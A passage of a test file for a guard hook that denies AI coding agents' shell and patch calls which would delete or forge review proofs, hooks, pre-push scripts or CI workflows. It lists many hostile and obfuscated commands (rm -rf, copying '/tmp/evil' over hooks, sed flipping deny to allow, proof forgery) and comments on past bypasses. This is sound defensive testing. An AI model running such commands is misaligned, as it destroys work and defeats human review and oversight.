  "cp /tmp/evil ~/.claude/../../../CRX_Manager/.claude/hooks/review-proof-guard.mjs",
  "cp /tmp/evil C:/Users/mason/.claude/../../../CRX_Manager/.husky/pre-push",
]) {
  assert.match(run({ tool_name: "Bash", tool_input: { command } }).stdout, /"permissionDecision":"deny"/, `repo .claude still denied: ${command}`);
}

// FORMER OVER-BLOCK. Segment splitting is not quote-aware, so a `|` inside a
// quoted regex splits the command and the fragment after it is read as an
// unallowlisted command head. Until 2026-10-02 that refused this plain read;
// since unvouched heads now warn instead of deny, it is allowed with a warning.
{
  const result = run({ tool_name: "Bash", tool_input: { command: 'grep -E "(typecheck|build)" .husky/pre-push' } });
  assert.equal(result.status, 0);
  assert.doesNotMatch(result.stdout, /permissionDecision/);
}

// A QUOTED `|` IN A PLAIN READ (Mason, 2026-10-29). The fragment after the `|`
// used to be read as a command head, so a search for the word `truncate` was
// DENIED as the `truncate` writer. Plain double-quoted reads are now split
// outside the quotes: allowed, and with no warning.
for (const command of [
  'grep -n "truncate\\|TRUNCATE" .claude/hooks/sql-safety.mjs .claude/hooks/bash-safety-lib.mjs | head -30',
  'grep -nE "rm|cp|mv" .husky/pre-push',
  'grep -c "tee|dd" .github/workflows/ci.yml && wc -l .claude/hooks/sql-safety.mjs',
]) {
  assert.equal(run({ tool_name: "Bash", tool_input: { command } }).stdout, "", `plain quoted read allowed silently: ${command}`);
}
// …while a real write, or any doubt about the quoting, keeps the old split and
// its denial: a pipe into a writer or a shell, a writer in its own segment,
// single quotes (where shells disagree), a quoted command name, a substitution,
// a redefinition, and a redirect.
for (const command of [
  'grep "x|y" .husky/pre-push | truncate -s 0 .husky/pre-push',
  'grep "x" .claude/hooks/a.mjs; truncate -s 0 .claude/hooks/a.mjs',
  'echo "a|b" | tee .husky/pre-push',
  'grep \'"\' .husky/x | truncate -s 0 .husky/pre-push \'"\'',
  'grep "a|b" x; "truncate" -s 0 .husky/pre-push',
  'tr"uncate" -s 0 .husky/pre-push',
  'grep "a|b" .husky/pre-push > .github/workflows/ci.yml',
  // Luna, PR #1193: PowerShell evaluates these arguments, and node runs any script.
  'echo "x|truncate" @(Set-Content .husky/pre-push "pwned")',
  'echo "x|truncate" (Set-Content .husky/pre-push "pwned")',
  'echo "x|truncate" $(Set-Content .husky/pre-push "pwned")',
  'node /tmp/write-guard.mjs "x|truncate" .husky/pre-push',
  // Luna round 2: a quoted find action.
  'find .husky/pre-push "-delete" | grep "x|truncate .husky/pre-push"',
  'echo "rm .husky/pre-push" | bash; rm .husky/pre-push',
  // Sol, PR #1193: git with an attached -c setting can run a pager.
  'git -ccore.pager=rm log .husky/pre-push | grep "x|truncate .husky/pre-push"',
]) {
  assert.match(run({ tool_name: "Bash", tool_input: { command } }).stdout, /"permissionDecision":"deny"/, `still denied: ${command}`);
}
// A substitution inside quotes still falls back to the old reading, so it is at
// least WARNED (as before this change), never silently trusted as a plain read.
for (const command of [
  'grep "$(truncate -s 0 .husky/pre-push)" x',
]) {
  assert.notEqual(run({ tool_name: "Bash", tool_input: { command } }).stdout, "", `not trusted as a plain read: ${command}`);
}
// …while the bracket-class form of the same read is allowed, which is the
// documented workaround. CodeRabbit, PR #530: this assertion used to pass a plain
// literal (`grep -E typecheck …`) that contains neither a bracket class nor the
// quoting which triggers the over-block — so it proved the workaround "worked"
// without ever exercising it, and would have stayed green if the workaround broke.
// The pattern below is the real thing: quoted, bracket-classed, and free of the
// `|` that splits the segment.
assert.equal(run({ tool_name: "Bash", tool_input: { command: 'grep -E "[t]ypecheck" .husky/pre-push' } }).stdout, "");

// Unreadable input still fails OPEN (a "*"-matcher guard must not lock every
// tool call on a stdin glitch) but now LOUDLY: a systemMessage names the skipped
// check and no permission decision is emitted, so the normal prompt still runs.
for (const input of ["{bad", "", '{"tool_name":"Bash","tool_in', "[]", "null", "42", "{}", '{"tool_input":{"command":"ls"}}', '{"tool_name":"Bash"}', '{"tool_name":{},"tool_input":{}}', '{"tool_name":"Bash","tool_input":42}', '{"tool_name":"Bash","tool_input":[]}', '{"tool_name":"  ","tool_input":{}}', '{"tool_name":"Bash","tool_input":"ls"}', '{"tool_name":"Write","tool_input":""}']) {
  const result = spawnSync(process.execPath, [hookPath], { encoding: "utf8", input });
  const label = `unreadable input ${JSON.stringify(input)}`;
  assert.equal(result.status, 0, `${label}: exits 0 (fails open)`);
  assert.equal(result.stderr, "", `${label}: no stderr`);
  const response = JSON.parse(result.stdout);
  assert.match(response.systemMessage || "", /review-proof-guard.*SKIPPED/, `${label}: loud warning`);
  // Exactly one key: no decision (an "allow" would skip the prompt; `continue:false`
  // would halt every call), and the Codex adapter forwards only a bare systemMessage.
  assert.deepEqual(Object.keys(response), ["systemMessage"], `${label}: warning only, no decision`);
}
// A readable, harmless call stays silent, so the warning means only "could not check".
assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command: "ls" } }, "readable harmless call");
// Sol (PR #823): a missing or unusable tool name must not skip the checks that do
// not need one. A protected target still DENIES; only a call that reaches the
// final allow gets the warning.
for (const [label, payload] of [
  ["no tool name, proof path", { tool_input: { file_path: ".claude/session-state/codex-review-abc.json" } }],
  ["object tool name, proof path", { tool_name: {}, tool_input: { file_path: ".claude/session-state/claude-review-push.json" } }],
  ["blank tool name, proof path", { tool_name: " ", tool_input: { path: ".claude/session-state/codex-review-abc.json" } }],
  ["no tool name, raw patch to proof", { tool_input: "*** Begin Patch\n*** Add File: .claude/session-state/codex-review-abc.json\n+{}\n*** End Patch" }],
]) {
  assertEntrypointDenied(payload, /REVIEW PROOF GUARD/, label);
}
// A parameterless tool sends an empty tool_input object; that is readable, not skipped.
assertEntrypointAllowed({ tool_name: "TodoRead", tool_input: {} }, "parameterless tool call");

// ── Narrowing, 2026-10-18 (adversarial review of the guard proposals) ─────────
// The state-dir rule used to deny ANY command naming ANY `.claude` path next to a
// word like rm/move/del. These are the reviewer's probe commands; they are reads
// or writes outside the review state and must pass now.
for (const command of [
  'grep -rn "move" ~/.claude/projects/C--CRX-Manager/memory',
  "echo note > ~/.claude/projects/C--CRX-Manager/memory/a.md",
  "echo note > C:/Users/mason/.claude/projects/x/memory/a.md",
  'git commit -m "docs: rm stale note in .claude/commands"',
  "cat .claude/hooks/a.mjs | grep -c rd",
  "cat > /tmp/note.txt <<'EOF'\nsee .claude/launch.json and rm the old one\nEOF",
  // P3 (2026-11-03): real refusals from 11/1–11/3. Work INSIDE a worktree, the
  // Temp scratchpad and ~/.claude/projects are not the review state.
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && git mv supabase/migrations/a.sql supabase/migrations/b.sql",
  "cd /c/CRX_Manager/.claude/worktrees/wt-a; git add .claude/schema-registry.json src/x.ts",
  "git -C C:/CRX_Manager/.claude/worktrees/wt-a mv docs/a.md docs/b.md",
  "rm -rf .claude/worktrees/wt-a/src",
  "rm -f C:/CRX_Manager/.claude/worktrees/wt-a/node_modules/.cache/x",
  "cd \"C:/CRX_Manager/.claude/worktrees/wt-a\" && python - <<'EOF'\nimport os\nos.remove('tmp.txt')\nEOF",
  "S=/c/Users/mason/AppData/Local/Temp/claude/C--CRX-Manager--claude-worktrees-wt-a/1/scratchpad/proof; rm -rf $S; mkdir -p $S",
  "rm -f C:/Users/mason/AppData/Local/Temp/claude/C--CRX-Manager--claude-worktrees-wt-a/1/scratchpad/a.json",
  "rm -f ~/.claude/projects/C--CRX-Manager/x/workflow.js && mv a.md ~/.claude/projects/C--CRX-Manager/memory/a.md",
  "echo x > C:/CRX_Manager/.claude/worktrees/wt-a/src/log.txt",
  "git add .claude/schema-registry.json src/a.ts && git commit -q -m \"move the rows; rm the stub\"",
  "W=C:/CRX_Manager/.claude/worktrees/wt-a; git -C \"$W\" mv a.md b.md && git -C \"$W\" commit -m \"Move a to b\"",
]) {
  assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command } }, `narrowed rule allows: ${command}`);
}
// …while the state dir, the whole `.claude` folder, globs that can reach it, and
// every worktree stay protected.
for (const command of [
  "rm -rf .claude",
  "rm -rf .claude/",
  "mv C:/CRX_Manager/.claude /tmp/x",
  "rm -rf .claude/*",
  "rm -rf .claude/s*",
  // Bash extglob aliases of the state dir (Codex connector, PR #956).
  "bash -O extglob -c 'rm -rf .claude/s@(ession-)state'",
  "rm -rf .claude/+(session-state)",
  "rm -rf .claude/!(hooks)",
  "rm -rf .clau@(de)",
  "rm -rf .c+(laude)/s@(ession-)state",
  "find .clau!(x)/s* -delete",
  "rm -rf {.claude/s@(ession-)state,x}",
  "rm -rf {x,.claude/x/..}",
  "rm -rf .claude/session-state",
  "echo x > .claude/session-state/anything.json",
  // P3 (2026-11-03): a worktree's own `.claude`, an unreadable or climbing path in
  // one, and a path-less wiper aimed at one still deny.
  "rm -rf .claude/worktrees/wt-a/.claude",
  "rm -rf C:/CRX_Manager/.claude/worktrees/wt-a/",
  "rm -rf C:/CRX_Manager/.claude/worktrees/*",
  "rm -rf .claude/worktrees/wt-*/src",
  "rm -rf .claude/worktrees/wt-a/src/$X",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf ../wt-b",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf .claude",
  // Luna, 2026-11-03: the worktree root itself, or a glob that reaches its `.claude`.
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf .",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf ./",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf *",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf .*",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf .[!.]*",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && mv . /tmp/x",
  "git -C C:/CRX_Manager/.claude/worktrees/wt-a rm -rf .",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf \"$TARGET\"",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf `echo x`",
  // Codex App on PR #1375: cmd.exe delayed expansion and caret escapes.
  "cd C:\\CRX_Manager\\.claude\\worktrees\\wt-a && rmdir /s /q !TARGET!",
  "cd C:\\CRX_Manager\\.claude\\worktrees\\wt-a && rmdir /s /q .^claude",
  "cd C:\\CRX_Manager\\.claude\\worktrees\\wt-a && del /s /q .cl^aude\\session-state",
  "git -C C:/CRX_Manager/.claude/worktrees/wt-a rm -r ../wt-b",
  "cd C:/CRX_Manager/.claude/worktrees && rm -rf wt-a",
  "git -C C:/CRX_Manager/.claude/worktrees/wt-a clean -fdx",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && find . -delete",
  "git -C C:/CRX_Manager/.claude/worktrees/wt-a rm -r --cached x && rm -rf C:/CRX_Manager/.claude/worktrees/wt-a",
  "echo x > C:/CRX_Manager/.claude/worktrees/wt-a/.claude/session-state/a.json",
  "echo x > .claude/worktrees/wt-a/src/$X",
  "W=C:/CRX_Manager/.claude/worktrees/wt-a; rm -rf \"$W\"",
  "W=C:/CRX_Manager/.claude/worktrees/wt-a; rm -rf $W/.claude",
  "W=C:/CRX_Manager/.claude/worktrees/wt-a; cd \"$W\" && rm -rf ../wt-b",
  "W=C:/CRX_Manager/.claude/worktrees/wt-a; W=/tmp; git -C \"$W\" rm -r x",
  "git add a && mv /tmp/x .claude/schema-registry.json",
  "rm -f .claude/caller-graph.json",
  // The home exclusion is anchored to a real home folder (Luna, PR #956 round 1).
  "rm -rf /tmp/Users/alice/.claude",
  "rm -rf C:/CRX/home/x/.claude",
  "rm -rf /tmp/~/.claude",
  "rm -rf /tmp/$HOME/.claude",
  "cp /tmp/payload .claude/./hooks/review-proof-guard.mjs",
  // Dot-segment aliases of the whole folder or the state dir (Codex connector, PR #956).
  "find .claude/./ -delete",
  "rsync -a --delete /tmp/empty/ .claude/./",
  "rm -rf .claude/hooks/../session-state",
  "rm -rf .claude/x/..",
  "echo x > .claude/hooks/../session-state/a.json",
  // Run-time-built paths below .claude (Codex connector, PR #956).
  "find .claude/s$(printf ession-state) -delete",
  "rsync --delete /tmp/empty/ .claude/s$(printf ession-state)/",
  "rm -rf .claude/$X",
  // Brace expansion and PowerShell arrays name the whole folder (CodeRabbit, PR #956).
  "rm -rf {.claude,}",
  "rm -rf {.claude,x}",
  "Remove-Item .claude,x -Recurse -Force",
  // Trusted files a plain copy or tee could forge before (reviewer probes).
  "cp /tmp/x.json .claude/session-state/migration-review-x.json",
  "echo {} | tee .claude/session-state/owner-approval-x.json",
  // The superseded-batch proof stands in for both apply reviewers (Sol, 2026-12-14).
  "cp /tmp/x.json .claude/session-state/superseded-batch-proof-a--b.json",
  "rm superseded-batch-proof-20270427170000_x--20270430100000_y.json",
  "node -e \"require('fs').writeFileSync('.claude/session-state/migration-review-x.json','{}')\"",
  "rm owner-approval-code-used-123456.json",
  "printf on > AUTOPILOT.on",
  "echo '{\"held\":false}' > hold.json",
  // Per-session latch names (Codex GitHub App, PR #1152): a bare find never names the state dir.
  "find . -name hold-session-a.json -delete",
  "rm hold.0123456789abcdef0123456789abcdef.json",
  "rm hold*.json",
  "find . -name 'hold?*.json' -delete",
  "find . -name 'hold[-.]*.json' -delete",
  "rm hold{-a,-b}.json",
  // A wildcard straight after "hold" needs no ".json" ending (Luna review, PR #1152).
  "find . -name 'hold-*' -delete",
  "rm hold*",
  "cp /tmp/clear.json hold-*",
  "rm hold.?*",
  "echo '{\"held\":false}' > hold-session-a.json",
  "printf x > hold.0123456789abcdef0123456789abcdef.json",
  "cp /tmp/snap.json applied-migrations.json",
  // Reviewer agents and commands are now enforcement surfaces.
  "cp /tmp/x .claude/agents/rls-security-reviewer.md",
  "echo x > .claude/commands/ship.md",
  // Skill and workflow sources too (Codex connector, PR #956).
  "rm -rf .claude/skills/codex-review",
  "rm -rf .claude/workflows",
]) {
  assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /./, `still denied: ${command}`);
}
// KI-107 (open): deletes inside a worktree that a per-part narrowing must keep refusing.
// Carried from closed PR #1536 so any future narrowing has to pass them; all refused today.
for (const command of [
  // The delete's own words, a pipe, a heredoc, a climbing cd, and a variable that is not provably one literal.
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && echo .. | xargs rm -rf",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && xargs rm -rf <<EOF\n..\nEOF",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && printf ../../wt-b | xargs rm -rf",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && xargs rm -rf <<EOF\n../../wt-b\nEOF",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && cat <<EOF | xargs rm -rf\n../../wt-b\nEOF",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && cd src && cd ../.. && rm -rf wt-b",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && printf '../wt-b' |\n xargs rm -rf",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && printf ../wt-b |&\nxargs rm -rf",
  "S=\"x; ../wt-b\"; cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf $S",
  "S='x\"'; cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf \"$S;/../wt-b\"",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && timeout 5 rm -rf ..",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && cd .. && rm -rf wt-b",
  "D=..; cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf \"$D\"",
  "D=C:/CRX_Manager/.claude/worktrees/wt-a; cd \"$D\" && rm -rf .",
  "D=/tmp/x; D=C:/CRX_Manager/.claude/worktrees/wt-a; cd \"$D\" && rm -rf .",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a && D=..; rm -rf \"$D\"",
  "R='$(echo ..)'; cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf $R",
  "S=/tmp/x; cd C:/CRX_Manager/.claude/worktrees/wt-a && rm -rf \"$S\" ../wt-b",
  // A separator the shell reads as text must not split the delete's argument.
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && mkdir -p 'safe;' && rm -rf 'safe;/../../../../../.claude'",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && mkdir -p \"s;\" && rm -rf \"s;/../../wt-b\"",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && mkdir -p s\\; && rm -rf s\\;/../../wt-b",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && rm -rf $'s\\x3b'/../../wt-b",
  "cd C:/CRX_Manager/.claude/worktrees/wt-a/src && rm -rf 's\n/../../wt-b'",
]) {
  assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } },
    /after cd into the repo's \.claude folder|touching the \.claude review state directory/, `KI-107 still denied: ${command}`);
}
// KNOWN OVER-BLOCK kept on purpose: a command that names the state dir ITSELF
// and also contains a destructive word anywhere still denies, even as a read.
// Telling a read from a write there needs the verb-to-target parser this file
// declines to write; naming the state dir is rare in ordinary work.
assertEntrypointDenied({ tool_name: "Bash", tool_input: { command: "ls .claude/session-state | grep del" } }, /./, "known over-block");
// Reading agents/commands stays allowed, and Edit/Write remain the way to change them.
assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command: "cat .claude/agents/rls-security-reviewer.md" } }, "agent read allowed");
assertEntrypointAllowed({ tool_name: "Edit", tool_input: { file_path: ".claude/commands/ship.md" } }, "command edit allowed");

// A delete or move AFTER cd into the repo's .claude names no protected path in its own
// segment; the cd target carries the protection across `&&`/`;` (Codex connector, PR #956).
// Main's guard denied every one of these.
for (const command of [
  "cd .claude/hooks && rm -f pr-merge-guard.mjs",
  "cd .claude/hooks; rm -f pr-merge-guard.mjs",
  "cd .claude/commands && rm -f ship.md",
  "cd .claude/agents && mv x.md y.md",
  "cd .claude/skills && rm -f codex-review/SKILL.md",
  "cd .claude/workflows && rm -f x.js",
  "pushd .claude/hooks && rm -f pr-merge-guard.mjs",
  "cd \"./.claude/hooks\" && rm -f pr-merge-guard.mjs",
  "cd C:/CRX_Manager/.claude/hooks && rm -f pr-merge-guard.mjs",
  "Set-Location .claude\\hooks; Remove-Item pr-merge-guard.mjs",
  // An unreadable cd target in a command that names the repo's .claude (CodeRabbit, PR #956).
  "D=.claude/hooks; cd $D && rm -f pr-merge-guard.mjs",
  "D=.claude/commands; cd \"$D\"; rm -f ship.md",
]) {
  assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /after cd into the repo's \.claude/, `cd-then-delete denied: ${command}`);
}
// The schema registry backs three schema checks; deleting, moving or overwriting it
// by shell is denied as main denied it, and reads stay allowed (Codex connector, PR #956).
for (const command of [
  "rm -f .claude/schema-registry.json",
  "mv .claude/schema-registry.json /tmp/x.json",
  "echo {} > .claude/schema-registry.json",
  "Remove-Item .claude\\schema-registry.json",
  "node -e \"1\" > .claude/schema-registry.json",
  // Every .json directly in .claude is a guard input (Codex connector, PR #956).
  "rm -f .claude/caller-graph.json",
  "mv .claude/caller-graph.json /tmp/x",
  "echo {} > .claude/caller-graph.json",
  "Remove-Item .claude\\caller-graph.json",
  "rm -f .claude/active-areas.json",
]) {
  assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /./, `registry write denied: ${command}`);
}
for (const command of [
  "cat .claude/schema-registry.json | head",
  "grep -n customers .claude/schema-registry.json",
  "cat .claude/caller-graph.json | head",
  "cp .claude/caller-graph.json /tmp/backup.json",
  "rm -f src/x.json",
]) {
  assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command } }, `registry read allowed: ${command}`);
}
// Reading after that cd, and deleting after a cd elsewhere, stay allowed.
for (const command of [
  "cd .claude/hooks && ls",
  "cd .claude/hooks && cat pr-merge-guard.mjs | head",
  "cd .claude/hooks && node --test guards.test.mjs",
  "cd src && rm -f x.tmp",
  "cd src && rm -f x.tmp && cd .. && ls",
  "D=src; cd $D && rm -f x.tmp",
  "cd $TMPDIR && rm -f x.tmp",
  "cd $D && ls .claude/hooks",
  "cd ~/.claude/projects/x/memory && rm -f old.md",
  // Reads and test runs inside a guard folder, including output sent to an absolute path.
  "cd .claude/hooks && node --test guards.test.mjs > /tmp/out.txt 2>&1",
  "cd .claude/hooks && node --test guards.test.mjs 2>/dev/null",
  "cd .github/workflows && grep -n on: ci.yml",
  "cd .husky && cat pre-push",
  "cd src && cp a.ts b.ts",
  "cd src && echo x > notes.txt",
  "cd .husky && grep -o exit pre-push",
  // A quoted `>` in a search pattern is not a redirect (Codex App, PR #3134).
  "cd .claude/hooks && grep -n \"=>\" review-proof-guard.mjs",
  "cd .claude/hooks && grep -n '>>' review-proof-guard.mjs",
  // A quoted `|` in a search pattern is not a pipe into a writer (Codex App, PR #3134).
  "cd .husky && grep -nE \"echo|tee\" pre-push",
]) {
  assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command } }, `cd allowed: ${command}`);
}
// Any obvious WRITE after cd into a guard folder, not only rm/mv in .claude (Opus
// review 2026-12-06: `cd .claude/hooks && cp /tmp/evil x.mjs` passed every guard).
for (const command of [
  "cd .claude/hooks && cp /tmp/evil x.mjs",
  "cd .claude/hooks && echo x > pr-merge-guard.mjs",
  "cd .claude/hooks && tee x.mjs < /tmp/evil",
  "cd .claude/hooks && sed -i s/deny/allow/ review-proof-guard.mjs",
  "cd .claude && cp /tmp/evil hooks/x.mjs",
  "cd .husky && cp /tmp/evil pre-push",
  "cd .husky; echo exit 0 > pre-push",
  "cd .husky && echo \"a>b\" > \"pre-push\"",
  "cd .husky && grep -n x pre-push | tee pre-push.bak",
  "cd .github/workflows && cp /tmp/evil.yml ci.yml",
  "cd .github && cp /tmp/evil.yml workflows/ci.yml",
  "cd .codex && cp /tmp/evil.json hooks.json",
  "cd .codex/hooks && cp /tmp/evil x.mjs",
  "pushd .husky && cp /tmp/evil pre-push",
  "Set-Location .husky; Copy-Item C:\\tmp\\evil pre-push",
  "cd C:/CRX_Manager/.husky && cp /tmp/evil pre-push",
  "D=.husky; cd $D && cp /tmp/evil pre-push",
  // Output flags write too (Terra, 2026-12-06).
  "cd .husky && sort -o pre-push /tmp/input",
  "cd .husky && git diff --output=pre-push HEAD~1 HEAD",
  "cd .github/workflows && curl -o ci.yml https://example.invalid/x",
  "cd src && cd ../.husky && cp /tmp/evil pre-push",
  // Leaving is never trusted: a cd can fail and popd returns silently (Terra round 2).
  "cd .husky; cd /nonexistent; cp /tmp/evil pre-push",
  "cd .husky && pushd /tmp && popd && cp /tmp/evil pre-push",
  "cd .claude/hooks && cat x.mjs && cd ../../src && cp a.ts b.ts",
  // cd options before the folder (Terra round 3).
  "cd -- .husky && cp /tmp/evil pre-push",
  "cd -P .husky && cp /tmp/evil pre-push",
  "Set-Location -Path:.husky; Copy-Item C:\\tmp\\evil pre-push",
  "cd /d .husky && copy C:\\tmp\\evil pre-push",
  // Accepted over-block (Mason, 2026-12-06, whole-command rule): a write BEFORE the cd.
  "cd src && cp a.ts b.ts && cd ../.husky && cat pre-push",
]) {
  assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /./, `cd-then-write denied: ${command}`);
}

// Native Codex apply_patch with the patch under tool_input.command (observed 2026-10-23). A patch
// that parses completely is a set of destination paths, not a shell command: destinations on the
// proof files, the state directory and the enforcement surface are denied like any path-field write,
// documentation that merely names them in prose is allowed, and any other envelope is refused.
const nativeCommandPatch = (...sections) => `*** Begin Patch\n${sections.join("\n")}\n*** End Patch\n`;
for (const { path: target, reason } of protectedPatchTargets) {
  for (const field of ["command", "cmd"]) {
    assertEntrypointDenied(
      { tool_name: "apply_patch", tool_input: { [field]: nativeCommandPatch(`*** Update File: ${target}`, "@@", "-old", "+new") } },
      reason,
      `${field} patch to ${target}`,
    );
  }
  assertEntrypointDenied(
    { tool_name: "apply_patch", tool_input: { command: nativeCommandPatch("*** Update File: docs/guard-notes.md", `*** Move to: ${target}`, "@@", "-old", "+new") } },
    reason,
    `command move onto ${target}`,
  );
}
for (const target of [".claude/hooks/migration-apply-guard.mjs", ".codex/hooks/codex-hook-adapter.mjs", "scripts/check-doc-drift.mjs", ".claude/settings.json"]) {
  assertEntrypointDenied(
    { tool_name: "apply_patch", tool_input: { command: nativeCommandPatch(`*** Update File: ${target}`, "@@", "-old", "+new") } },
    /through a path field/,
    `command patch to enforcement surface ${target}`,
  );
}
assertEntrypointAllowed(
  { tool_name: "apply_patch", tool_input: { command: nativeCommandPatch("*** Add File: src/ordinary.ts", "+export const ordinary = 1;") } },
  "ordinary native source edit in tool_input.command",
);
assertEntrypointAllowed(
  { tool_name: "apply_patch", tool_input: { command: nativeCommandPatch(
    "*** Update File: docs/reference/agent-guardrails.md", "@@", "-old",
    "+Proof lives in .claude/session-state/claude-review-push.json; the gates are .claude/hooks/migration-apply-guard.mjs and .husky/pre-push.",
  ) } },
  "documentation patch that names proof and gate files in prose",
);
const wellFormedNative = nativeCommandPatch("*** Add File: src/ordinary.ts", "+export const ordinary = 1;");
for (const [label, tool_input] of Object.entries({
  "no End line": { command: "*** Begin Patch\n*** Add File: src/a.ts\n+a\n" },
  "text after End": { command: `${wellFormedNative}echo done\n` },
  "command and cmd": { command: wellFormedNative, cmd: wellFormedNative },
  "command and patch": { command: wellFormedNative, patch: wellFormedNative },
  "command is an array": { command: ["apply_patch", wellFormedNative] },
})) {
  assertEntrypointDenied({ tool_name: "apply_patch", tool_input }, /could not be verified as a well-formed native patch/, `malformed native envelope: ${label}`);
}
// Only the exact native tool is taken off the shell route: the same text from a shell tool or an MCP
// tool is still scanned as a shell command (prose naming a proof file is denied there).
for (const tool_name of ["Bash", "PowerShell", "mcp__x__apply_patch", "Apply_Patch"]) {
  assertEntrypointDenied(
    { tool_name, tool_input: { command: nativeCommandPatch("*** Update File: docs/a.md", "@@", "-old", "+Proof lives in .claude/session-state/claude-review-push.json") } },
    /review proof/i,
    `${tool_name} carrying a patch is still scanned as a shell command`,
  );
}

// Here-document text written by cat/tee into a note names no target
// (2026-11-07, Mason: a hand-over note naming a worktree path was refused).
for (const command of [
  "cat >> /c/Users/mason/AppData/Local/notes/handover.md <<'EOF'\nDo not rm -rf .claude/worktrees/peaceful-franklin-16bbb4 until its PR lands.\nEOF",
  "tee -a /c/Users/mason/notes/a.md <<'EOF'\nmv .claude/session-state aside? Never.\nEOF",
]) assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command } }, `here-document note: ${command.split("\n")[0]}`);
// 2026-12-06 (Mason, r8): a plain note that only MENTIONS a review-proof path is not a
// proof write. Strict note shapes: quoted file, "WORD" delimiter, `cat <<'WORD' > FILE`.
const NOTE = "C:/Claude/crx-ci-watch/prs/3179.md";
const NOTE_BODY = `Review proof kept at C:/CRX_wt/x/${PROOF} (clean).`;
for (const command of [
  `cat > ${NOTE} <<'EOF'\n${NOTE_BODY}\nEOF`,
  `cat > "${NOTE}" <<'EOF'\n${NOTE_BODY}\nEOF`,
  `cat >> ${NOTE} <<"EOF"\n${NOTE_BODY}\nEOF`,
  `cat <<'EOF' > ${NOTE}\n${NOTE_BODY}\nEOF`,
  `cat <<"EOF" >> "${NOTE}"\n${NOTE_BODY}\nEOF`,
  `tee -a '${NOTE}' <<'EOF'\n${NOTE_BODY}\nEOF`,
]) assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command } }, `note mentioning a proof path: ${command.split("\n")[0]}`);
// Real proof writes and note shapes that could run text stay refused.
for (const [command, label] of [
  [`cat > ${NOTE} <<EOF\n${NOTE_BODY}\nEOF`, "unquoted delimiter (the note body would expand)"],
  [`cat > ${NOTE} <<'EOF'\n$(cat ${PROOF})\nEOF\nrm -f x`, "text after the closing line"],
  [`cat > "${PROOF}" <<'EOF'\n{}\nEOF`, "quoted proof file written"],
  [`cat <<'EOF' > ${PROOF}\n{}\nEOF`, "cat <<WORD > proof"],
  [`cat <<"EOF" >> "${PROOF}"\n{}\nEOF`, "cat <<WORD >> quoted proof"],
  [`tee -a '${PROOF}' <<'EOF'\n{}\nEOF`, "tee into a quoted proof"],
  [`cat <<'EOF' > ${NOTE} && echo '{}' > ${PROOF}\n${NOTE_BODY}\nEOF`, "note head chained to a proof write"],
  [`echo '{}' > ${PROOF}`, "echo into a proof"],
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.match(result.stdout, /"permissionDecision":"deny"/, `still denied: ${label}`);
}
for (const [command, label] of [
  ["rm -rf .claude/session-state", "plain rm"],
  ["mv .claude/session-state /tmp/x", "plain mv"],
  ["rm -rf .claude/worktrees/wt-a", "rm of a worktree"],
  ['bash -c "rm -rf .claude/session-state"', "bash -c"],
  ["bash <<'EOF'\nrm -rf .claude/session-state\nEOF", "here-document fed to bash"],
  ["cat <<'EOF' | sh\nmv .claude/session-state /tmp/x\nEOF", "cat piped into sh"],
  ["cat > x.sh <<'EOF'\nrm -rf .claude/session-state\nEOF\nbash x.sh", "written script run later"],
  ["cat <<'EOF' | while read d; do rm -rf \"$d\"; done\n.claude/session-state\nEOF", "body read as a path by a loop"],
  ["cat <<'EOF' | xargs rm -rf\n.claude/session-state\nEOF", "body read as a path by xargs"],
  ["cat > list <<'EOF'\n.claude/session-state\nEOF\nrm -rf $(cat list)", "body read back by a substitution"],
  ["python - <<'EOF'\nopen('.claude/session-state/claude-review-push.json','w').write('{}')\nEOF", "python forging a proof"],
  ["cat > .claude/session-state/claude-review-push.json <<'EOF'\n{}\nEOF", "cat writing a proof"],
  ["cat(){ bash; }; cat <<'EOF'\nrm -rf .claude/session-state\nEOF", "a function named cat"],
  // A substitution can build the write target from a here-document (Codex App, PR #1632).
  ["cat > \"$(cat <<'X'\n.claude/session-state/claude-review-push.json\nX\n)\" <<'E'\n{}\nE", "a proof path built by $( ) from a here-document"],
